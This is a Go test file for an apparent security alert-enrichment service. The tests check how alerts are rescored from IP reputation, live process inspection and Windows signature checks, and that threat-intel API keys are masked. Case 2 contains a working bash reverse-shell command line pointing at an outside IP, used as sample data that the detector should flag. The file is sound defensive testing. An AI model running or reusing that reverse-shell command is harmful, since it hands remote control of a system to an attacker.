package main

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/gin-gonic/gin"

	"sentinel/pkg/server/enrichment"
)

func TestAlertEnrichment_RescoresLikelyFPAndLikelyTP(t *testing.T) {
	store := NewAlertEnrichmentStore()

	// Case 1: noisy Sigma rule on port 443 + known clean service IP -> likely_fp.
	store.Ensure("a-fp", "e-1", "83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871", "54.37.79.68", 443, 95)
	enr := store.AttachIPReputation("a-fp", "e-1", &enrichment.IPReputation{
		IP:            "54.37.79.68",
		Score:         0,
		Verdict:       "not_flagged",
		CommonService: true,
		Sources:       []string{"greynoise"},
	})
	if enr == nil {
		t.Fatal("expected enrichment")
	}
	if enr.AdjustedScore != 55 {
		t.Fatalf("expected adjusted score 55 (95 - 25 - 15), got %d", enr.AdjustedScore)
	}
	if enr.VerdictHint != "likely_fp" {
		t.Fatalf("expected likely_fp, got %q", enr.VerdictHint)
	}

	// Case 2: live inspect_pid shows stdio socket + /dev/tcp/ -> likely_tp.
	store.Ensure("a-tp", "e-2", "83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871", "185.10.10.10", 4444, 60)
	store.RegisterInspection("inspect_1", "a-tp", "e-2")
	payload, _ := json.Marshal(ProcessInspectionResult{
		PID:         1234,
		Alive:       true,
		Exe:         "/usr/bin/bash",
		CommandLine: "bash -i >& /dev/tcp/185.10.10.10/4444 0>&1",
		StdioSocket: true,
	})
	tp, ok := store.CompleteInspection("inspect_1", true, string(payload))
	if !ok || tp == nil {
		t.Fatal("expected completed inspection")
	}
	if tp.VerdictHint != "likely_tp" || tp.AdjustedScore != 100 {
		t.Fatalf("expected likely_tp with score 100, got %s (%d)", tp.VerdictHint, tp.AdjustedScore)
	}

	// Case 3: live inspect_pid shows valid Microsoft signature in WinSxS -> likely_fp.
	store.Ensure("a-ms", "e-3", "seq-dropper-exec", "", 0, 80)
	store.RegisterInspection("inspect_ms", "a-ms", "e-3")
	msPayload, _ := json.Marshal(ProcessInspectionResult{
		PID:           18416,
		Alive:         true,
		Name:          "TiWorker.exe",
		Exe:           `C:\Windows\WinSxS\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.26100.10248_none_51ad9cac74a02bdd\TiWorker.exe`,
		CommandLine:   `TiWorker.exe -Embedding`,
		SignedChecked: true,
		SignedValid:   true,
		CatalogSigned: true,
		Signer:        "Microsoft Corporation",
	})
	ms, ok := store.CompleteInspection("inspect_ms", true, string(msPayload))
	if !ok || ms == nil {
		t.Fatal("expected completed Microsoft inspection")
	}
	if ms.VerdictHint != "likely_fp" || ms.AdjustedScore != 50 {
		t.Fatalf("expected likely_fp with score 50 (80 - 30), got %s (%d)", ms.VerdictHint, ms.AdjustedScore)
	}

	// Case 4: live inspect_pid shows invalid signature in WinSxS -> likely_tp.
	store.Ensure("a-bad-sig", "e-4", "seq-dropper-exec", "", 0, 80)
	store.RegisterInspection("inspect_bad", "a-bad-sig", "e-4")
	badPayload, _ := json.Marshal(ProcessInspectionResult{
		PID:           18417,
		Alive:         true,
		Name:          "TiWorker.exe",
		Exe:           `C:\Windows\WinSxS\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.26100.10248_none_51ad9cac74a02bdd\TiWorker.exe`,
		SignedChecked: true,
		SignedValid:   false,
	})
	bad, ok := store.CompleteInspection("inspect_bad", true, string(badPayload))
	if !ok || bad == nil {
		t.Fatal("expected completed invalid-signature inspection")
	}
	if bad.VerdictHint != "likely_tp" || bad.AdjustedScore != 100 {
		t.Fatalf("expected likely_tp with score 100 (80 + 20), got %s (%d)", bad.VerdictHint, bad.AdjustedScore)
	}

	// Case 5: Linux Reverse Shell Indicator on 443 with unflagged IP and live stdio_socket=false -> needs_review (60).
	store.Ensure("a-stdio-false", "e-5", "83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871", "57.129.98.79", 443, 95)
	store.AttachIPReputation("a-stdio-false", "e-5", &enrichment.IPReputation{
		IP:      "57.129.98.79",
		Score:   0,
		Verdict: "not_flagged",
		Sources: []string{"abuseipdb", "greynoise"},
	})
	store.RegisterInspection("inspect_stdio_false", "a-stdio-false", "e-5")
	sfPayload, _ := json.Marshal(ProcessInspectionResult{
		PID:         31786,
		Alive:       true,
		Name:        "bash",
		Exe:         "/usr/bin/bash",
		CommandLine: "bash",
		User:        "root",
		StdioSocket: false,
	})
	sf, ok := store.CompleteInspection("inspect_stdio_false", true, string(sfPayload))
	if !ok || sf == nil {
		t.Fatal("expected completed stdio_socket=false inspection")
	}
	if sf.AdjustedScore != 60 {
		t.Fatalf("expected adjusted score 60 (95 - 10 - 15 - 10), got %d (factors=%+v)", sf.AdjustedScore, sf.Factors)
	}
	if sf.VerdictHint != "needs_review" {
		t.Fatalf("expected needs_review, got %q", sf.VerdictHint)
	}
	foundStdioFalse := false
	for _, f := range sf.Factors {
		if f.Name == "stdio_not_socket" && f.Delta == -10 {
			foundStdioFalse = true
		}
	}
	if !foundStdioFalse {
		t.Fatalf("expected stdio_not_socket (-10) factor, got %+v", sf.Factors)
	}

	// Case 6: Same live stdio_socket=false with malicious IP -> stdio_not_socket must NOT apply.
	store.Ensure("a-stdio-false-mal", "e-6", "83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871", "185.10.10.10", 443, 95)
	store.AttachIPReputation("a-stdio-false-mal", "e-6", &enrichment.IPReputation{
		IP:      "185.10.10.10",
		Score:   90,
		Verdict: "malicious",
		Sources: []string{"abuseipdb"},
	})
	store.RegisterInspection("inspect_stdio_false_mal", "a-stdio-false-mal", "e-6")
	sfm, ok := store.CompleteInspection("inspect_stdio_false_mal", true, string(sfPayload))
	if !ok || sfm == nil {
		t.Fatal("expected completed malicious-IP inspection")
	}
	for _, f := range sfm.Factors {
		if f.Name == "stdio_not_socket" {
			t.Fatalf("stdio_not_socket must not apply when IP is malicious, got factors=%+v", sfm.Factors)
		}
	}
	if sfm.VerdictHint != "likely_tp" {
		t.Fatalf("expected likely_tp, got %q (score=%d)", sfm.VerdictHint, sfm.AdjustedScore)
	}

	// Case 7: activity_class=legitimate on registry/* alerts is contextual only (no automatic -20 discount).
	store.Ensure("a-legit", "e-7", "registry/create", "", 0, 80)
	store.SetActivityClass("a-legit", "legitimate")
	legit := store.Get("a-legit")
	if legit == nil || legit.AdjustedScore != 80 || legit.VerdictHint != "likely_tp" {
		t.Fatalf("expected activity_class=legitimate on registry/create NOT to apply blind -20 discount, got %+v", legit)
	}
	foundContextual := false
	for _, f := range legit.Factors {
		if f.Name == "activity_class_legitimate_contextual_only" && f.Delta == 0 {
			foundContextual = true
		}
	}
	if !foundContextual {
		t.Fatalf("expected activity_class_legitimate_contextual_only factor, got %+v", legit.Factors)
	}
}

func TestThreatIntelSettings_MasksKeysAndHotReloads(t *testing.T) {
	gin.SetMode(gin.TestMode)
	var reloadedSources []string
	mgr := NewThreatIntelSettingsManager(context.Background(), nil, func(cfg *enrichment.ThreatIntelConfig) {
		reloadedSources = cfg.EnabledSources()
	})
	srv := &Server{tiSettings: mgr}
	r := gin.New()
	api := r.Group("/api/v1")
	api.Use(func(c *gin.Context) {
		c.Set("auth_role", RoleAdmin)
		c.Next()
	})
	registerThreatIntelSettingsRoutes(api, srv)

	// PUT a new AbuseIPDB key.
	body := `{"abuseipdb_api_key":"supersecretkey123456","abuseipdb_enabled":true,"rdap_enabled":true,"rdns_enabled":false}`
	req := httptest.NewRequest(http.MethodPut, "/api/v1/settings/threat-intel", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("PUT failed: %d %s", rec.Code, rec.Body.String())
	}
	if strings.Contains(rec.Body.String(), "supersecretkey123456") {
		t.Fatal("response leaked raw API key!")
	}
	if len(reloadedSources) != 1 || reloadedSources[0] != "abuseipdb" {
		t.Fatalf("expected hot-reload with abuseipdb, got %v", reloadedSources)
	}

	// GET must return masked key and updated toggles.
	reqGet := httptest.NewRequest(http.MethodGet, "/api/v1/settings/threat-intel", nil)
	recGet := httptest.NewRecorder()
	r.ServeHTTP(recGet, reqGet)
	if recGet.Code != http.StatusOK {
		t.Fatalf("GET failed: %d", recGet.Code)
	}
	var resp ThreatIntelSettingsResponse
	if err := json.Unmarshal(recGet.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode GET failed: %v", err)
	}
	if !resp.AbuseIPDBKeySet || resp.AbuseIPDBKeyMask != "supe...3456" {
		t.Fatalf("unexpected mask: set=%v mask=%q", resp.AbuseIPDBKeySet, resp.AbuseIPDBKeyMask)
	}
	if resp.RDNSEnabled {
		t.Fatal("expected rdns_enabled=false")
	}
}
